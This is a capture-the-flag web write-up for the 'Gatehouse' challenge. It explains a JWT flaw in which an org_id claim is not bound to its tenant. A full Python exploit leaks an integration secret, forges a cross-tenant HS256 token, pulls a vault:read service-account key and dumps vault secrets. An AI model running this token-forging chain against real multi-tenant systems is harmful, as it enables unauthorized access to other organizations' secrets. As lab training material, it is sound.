---
title: "Gatehouse"
ctf: "RxR CTF"
date: 2026-11-27
category: web
difficulty: medium
points: 100
flag_format: "RxR{...}"
author: "Buffy"
---

# Gatehouse

## Summary

Gatehouse issues integration JWTs signed with HS256 using an integration's `client_secret`, but does not bind/verify the `org_id` claim to the integration's owning organization. A Veridian member can read an integration secret, forge a token claiming `org_gatehouse_internal_01`, enumerate internal service accounts, retrieve a `vault:read` key, and read the internal vault flag.

## Solution

### Step 1: Recon and obtain a signing secret

Log in as `redx@redx.io / RedX2026!`. `/api/developer/docs` reveals integration tokens are HS256 JWTs with claims `sub, client_id, org_id, type`, signed by integration `client_secret`. As a Veridian member with `integrations:read`, fetch:

- `GET /api/integrations/org_veridian_analytics_01/integ_veridian_github_01` -> leaks `client_secret`.

### Step 2: Forge cross-tenant token and pivot to vault

Sign a JWT with the leaked secret but set `org_id=org_gatehouse_internal_01`. Use it as `Authorization: Bearer <token>` to list internal service accounts and fetch the service account API key, then read the internal vault with `X-Service-Account-Key`.

```python
#!/usr/bin/env python3
import base64, json, hmac, hashlib, sys, requests

base = sys.argv[1].rstrip("/")
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"

# Login
s.post(f"{base}/api/auth/login", json={"email": "redx@redx.io", "password": "RedX2026!"}, timeout=30).raise_for_status()

# Leak integration secret
integ = s.get(f"{base}/api/integrations/org_veridian_analytics_01/integ_veridian_github_01", timeout=30).json()["integration"]
secret = integ["client_secret"].encode()

# Forge JWT with internal org_id
def b64(d):
    return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=")

header = {"alg": "HS256", "typ": "JWT"}
payload = {
    "sub": integ["id"],
    "client_id": integ["client_id"],
    "org_id": "org_gatehouse_internal_01",
    "type": "integration",
}
msg = b64(header) + b"." + b64(payload)
sig = base64.urlsafe_b64encode(hmac.new(secret, msg, hashlib.sha256).digest()).rstrip(b"=")
tok = (msg + b"." + sig).decode()

hdr = {"Authorization": f"Bearer {tok}"}
sas = s.get(f"{base}/api/service-accounts/", headers=hdr, timeout=30).json()["service_accounts"]
sa = next(x for x in sas if "vault:read" in x["scopes"])
key = s.get(f"{base}/api/service-accounts/{sa['id']}/key", headers=hdr, timeout=30).json()["service_account"]["api_key"]

vault = s.get(f"{base}/api/vault/org_gatehouse_internal_01/secrets",
              headers={"X-Service-Account-Key": key}, timeout=30).json()
for sec in vault["secrets"]:
    if "RxR{" in sec.get("value", ""):
        print(sec["value"])
```

```console
$ python3 solve.py https://5e6fc192-1b9d-4676-980f-94fd32572001.redx.site
RxR{01bdae89-489e-4ca8-96d0-0a1b8098ca9d}
```

## Flag

```
RxR{01bdae89-489e-4ca8-96d0-0a1b8098ca9d}
```

## Notes

- Root cause: integration JWT verification checks HS256 signature but trusts attacker-controlled `org_id` claim without binding it to the integration's owning org, enabling cross-tenant authorization.
- Impact chain: integration secret disclosure -> forged cross-tenant integration token -> internal service account key disclosure -> internal vault secret read.
